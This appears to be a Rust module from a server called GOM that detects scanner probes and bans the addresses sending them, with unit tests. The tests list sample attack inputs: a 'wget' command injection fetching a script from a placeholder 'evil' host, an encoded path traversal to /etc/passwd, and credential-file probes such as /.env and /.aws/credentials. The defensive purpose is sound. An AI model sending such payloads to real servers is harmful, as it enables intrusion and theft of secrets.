//! Telling attack probes from honest requests.
//!
//! Anything listening on the open internet is scanned for other people's
//! holes: `/wp-login.php`, `/cgi-bin/test`, `/.env`, command injections
//! carrying `wget`. GOM is none of those things — its routes are a fixed
//! list and its page is built in — so a request for one is an attack by
//! definition, and the address that sent it is banned on sight
//! (`security.ban_patterns`, `security.ban_hours`).
//!
//! Everything here is a pure function over strings, which is what lets the
//! rules be tested exhaustively — including the test that matters most: that
//! nothing GOM actually serves ever reads as an attack.
//!
//! Two deliberate choices, both learned from the shape of the problem:
//!
//! - **The address is the socket's, never a header's.** `X-Forwarded-For` is
//!   whatever the client typed; believing it would let a scanner dodge a ban
//!   by claiming the whitelist's address, or earn somebody else one.
//! - **Patterns are matched against the decoded path, not the query** — a
//!   legitimate request's query can carry text a person typed. The query is
//!   only searched on a request nothing answers (see
//!   [`strike_of_unmatched`]), where no honest text ever flows.

/// An address as the ban table spells it: lowercased, and an IPv4 address
/// unwrapped from its IPv6 coat — `::ffff:1.2.3.4` and `1.2.3.4` are the
/// same caller, and a table holding both spellings would ban one of them.
pub fn canonical_host(host: &str) -> String {
    let host = host.trim().to_lowercase();
    match host.strip_prefix("::ffff:") {
        Some(bare) if bare.contains('.') => bare.to_string(),
        _ => host,
    }
}

/// Whether a whitelist pattern covers a host. `*` matches any run of
/// characters, anywhere: `192.168.2.*` is a neighbourhood, `*` is everyone.
///
/// Not [`crate::perm::profile::matches_host`], which only knows `*` alone
/// and a leading `*.` — written for domain names, where `192.168.2.*` would
/// only ever match itself.
pub fn host_matches(pattern: &str, host: &str) -> bool {
    let pattern = pattern.trim().to_lowercase();
    let host = canonical_host(host);
    if pattern.is_empty() {
        return false;
    }
    // Greedy left-to-right: each literal piece must appear in order, the
    // first anchored at the start, the last at the end.
    let mut rest = host.as_str();
    let pieces: Vec<&str> = pattern.split('*').collect();
    let ends_open = pattern.ends_with('*');
    for (i, piece) in pieces.iter().enumerate() {
        if piece.is_empty() {
            continue;
        }
        if i == 0 {
            let Some(after) = rest.strip_prefix(piece) else {
                return false;
            };
            rest = after;
        } else {
            let Some(at) = rest.find(piece) else {
                return false;
            };
            rest = &rest[at + piece.len()..];
        }
    }
    ends_open || pieces.last().is_some_and(|p| p.is_empty()) || rest.is_empty()
}

/// Whether any whitelist entry covers this host.
pub fn whitelisted(host: &str, list: &[String]) -> bool {
    list.iter().any(|pattern| host_matches(pattern, host))
}

/// Percent-decoding, lowercased, for matching only.
///
/// Scanners hide their probes behind encoding — `%2e%2e` for `..`,
/// `wp%2Dlogin` — so the rules read what the request *means* rather than how
/// it was spelled. Bytes that are not UTF-8 come through lossily, which is
/// fine for matching: no pattern contains a replacement character.
fn decoded(text: &str) -> String {
    let bytes = text.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%'
            && i + 2 < bytes.len() + 1
            && let (Some(hi), Some(lo)) = (
                bytes.get(i + 1).copied().and_then(hex),
                bytes.get(i + 2).copied().and_then(hex),
            )
        {
            out.push(hi * 16 + lo);
            i += 3;
        } else {
            out.push(bytes[i]);
            i += 1;
        }
    }
    String::from_utf8_lossy(&out).to_lowercase()
}

fn hex(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

/// Why a request earns an instant ban, if it does.
///
/// Three shapes, each something GOM could never be asked for honestly:
/// a configured pattern in the decoded path; a `CONNECT`, or a request for a
/// whole other URL (`GET http://...`), which is what an open-proxy scanner
/// sends; and a `..` step in the decoded path, which `safe_path` refuses
/// anyway when it is spelled plainly — this reads it through the encoding.
pub fn strike_of(method: &str, path: &str, absolute: bool, patterns: &[String]) -> Option<String> {
    if method.eq_ignore_ascii_case("connect") || absolute {
        return Some("proxy probe".to_string());
    }
    let path = decoded(path);
    if path.split(['/', '\\']).any(|part| part == "..") {
        return Some("..".to_string());
    }
    pattern_in(&path, patterns)
}

/// The same question for a request nothing answered, where the query is
/// searched too — `/shell?cd+/tmp;wget+http://...` keeps its payload there,
/// and no honest text flows through a URL nothing serves.
pub fn strike_of_unmatched(query: &str, patterns: &[String]) -> Option<String> {
    pattern_in(&decoded(query), patterns)
}

fn pattern_in(text: &str, patterns: &[String]) -> Option<String> {
    patterns
        .iter()
        .map(|p| p.trim().to_lowercase())
        .find(|p| !p.is_empty() && text.contains(p.as_str()))
}

/// Extensions a request might honestly want.
///
/// The web root serves any file an operator puts in it, so "an extension GOM
/// does not ship" is not proof of an attack — three people following one
/// dead link to a renamed `guide.pdf` must not teach the server that `.pdf`
/// is a weapon. This is everything `content_type` knows plus the ordinary
/// web furniture, and [`candidate_of`] only suspects what is outside it.
const BENIGN: &[&str] = &[
    "html", "htm", "css", "js", "json", "svg", "png", "jpg", "jpeg", "webp", "gif", "ico",
    "woff2", "txt", "md", "pdf", "wasm", "map", "xml", "csv", "mp3", "mp4", "ogg", "wav",
    "webm", "zip", "gz", "ttf", "otf", "woff", "webmanifest", "toml", "yaml", "yml", "wad",
];

/// The probe-shaped part of a URL nothing answered, for learning.
///
/// Only two shapes are suspected, both things a browser never asks for by
/// accident: a dotfile segment (`/.aws/credentials` → `.aws`) and an
/// extension outside [`BENIGN`] (`/console.jsp` → `.jsp`). The world counts
/// how many different addresses ask for each, and past
/// `security.learn_after` the shape joins `security.ban_patterns` itself.
pub fn candidate_of(path: &str) -> Option<String> {
    let path = decoded(path);
    for segment in path.split('/') {
        if let Some(name) = segment.strip_prefix('.')
            && !name.is_empty()
            && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
        {
            return Some(format!(".{name}"));
        }
    }
    let last = path.rsplit('/').next().unwrap_or_default();
    let (stem, ext) = last.rsplit_once('.')?;
    if stem.is_empty()
        || ext.is_empty()
        || ext.len() > 5
        || !ext.chars().all(|c| c.is_ascii_alphanumeric())
        || BENIGN.contains(&ext)
    {
        return None;
    }
    Some(format!(".{ext}"))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn defaults() -> Vec<String> {
        crate::config::Security::default().ban_patterns
    }

    #[test]
    fn an_address_has_one_spelling() {
        assert_eq!(canonical_host("::FFFF:192.168.2.6"), "192.168.2.6");
        assert_eq!(canonical_host("192.168.2.6"), "192.168.2.6");
        assert_eq!(canonical_host("::1"), "::1");
        assert_eq!(canonical_host("2001:DB8::7"), "2001:db8::7");
    }

    #[test]
    fn the_whitelist_takes_wildcards_anywhere() {
        assert!(host_matches("127.0.0.1", "127.0.0.1"));
        assert!(host_matches("192.168.2.*", "192.168.2.6"));
        assert!(host_matches("192.168.2.*", "::ffff:192.168.2.200"));
        assert!(!host_matches("192.168.2.*", "192.168.20.6"));
        assert!(!host_matches("192.168.2.*", "10.0.0.1"));
        assert!(host_matches("*", "203.0.113.9"));
        assert!(host_matches("10.*.3.*", "10.9.3.44"));
        assert!(!host_matches("10.*.3.*", "10.9.4.44"));
        assert!(host_matches("*.example.com", "mud.example.com"));
        assert!(!host_matches("*.example.com", "notexample.com"));
        assert!(!host_matches("", "anything"));
        assert!(whitelisted("127.0.0.1", &["10.0.0.1".into(), "127.0.0.*".into()]));
        assert!(!whitelisted("203.0.113.9", &["127.0.0.1".into(), "::1".into()]));
    }

    #[test]
    fn classic_probes_strike_and_encoding_does_not_hide_them() {
        for path in [
            "/wp-login.php",
            "/admin/index.PHP",
            "/cgi-bin/luci",
            "/.env",
            "/.git/config",
            "/phpMyAdmin/index.php",
            "/wp%2Dlogin.php",
            "/boaform/admin/formLogin",
            "/shell.asp",
            "/owa/auth.aspx",
            "/download?url=wget%20http://evil",
        ] {
            assert!(strike_of("GET", path, false, &defaults()).is_some(), "{path}");
        }
        assert_eq!(
            strike_of("GET", "/a/%2e%2e/%2e%2e/etc/passwd", false, &defaults()).as_deref(),
            Some("..")
        );
        assert_eq!(
            strike_of("CONNECT", "example.com:443", false, &defaults()).as_deref(),
            Some("proxy probe")
        );
        assert_eq!(
            strike_of("GET", "/", true, &defaults()).as_deref(),
            Some("proxy probe")
        );
    }

    #[test]
    fn the_query_only_counts_on_a_request_nothing_answered() {
        // Somebody may type anything into text that ends up in a query.
        assert!(strike_of("GET", "/api/object/5", false, &defaults()).is_none());
        assert!(strike_of_unmatched("cd+/tmp;wget+http://evil/x.sh", &defaults()).is_some());
        assert!(strike_of_unmatched("v=12345678", &defaults()).is_none());
    }

    #[test]
    fn everything_gom_actually_serves_is_innocent() {
        let patterns = defaults();
        let mut served: Vec<String> = [
            "/", "/login", "/create", "/guest", "/splash", "/tokenise", "/version",
            "/whoami", "/logout", "/ws", "/api/object/12", "/api/script/12",
            "/api/attr/12/DESC", "/api/world", "/picture/12", "/picture/12/thumb",
            "/sound/12", "/upload/12", "/transfer/to/12", "/mail/attach",
            "/transfer/f00f/file", "/transfer/f00f/view", "/mail/5/file/0",
            "/doom/sfx/dspistol",
        ]
        .map(str::to_string)
        .to_vec();
        for (name, _) in crate::web_assets::ASSETS {
            served.push(format!("/{name}"));
        }
        for path in served {
            assert!(
                strike_of("GET", &path, false, &patterns).is_none(),
                "{path} reads as an attack"
            );
            assert!(
                candidate_of(&path).is_none(),
                "{path} reads as a probe worth learning"
            );
        }
    }

    #[test]
    fn candidates_are_probe_shaped_and_nothing_else() {
        assert_eq!(candidate_of("/console.jsp2").as_deref(), Some(".jsp2"));
        assert_eq!(candidate_of("/.aws/credentials").as_deref(), Some(".aws"));
        assert_eq!(candidate_of("/backup/site.sql").as_deref(), Some(".sql"));
        assert_eq!(candidate_of("/cgi/test%2Ecfm").as_deref(), Some(".cfm"));
        // Ordinary web furniture is not a probe, found or not.
        for path in [
            "/guide.pdf", "/notes.txt", "/music/track.mp3", "/missing/page",
            "/favicon.ico", "/robots.txt", "/sitemap.xml", "/a.b.verylongext",
            "/picture/99/thumb",
        ] {
            assert_eq!(candidate_of(path), None, "{path}");
        }
    }
}
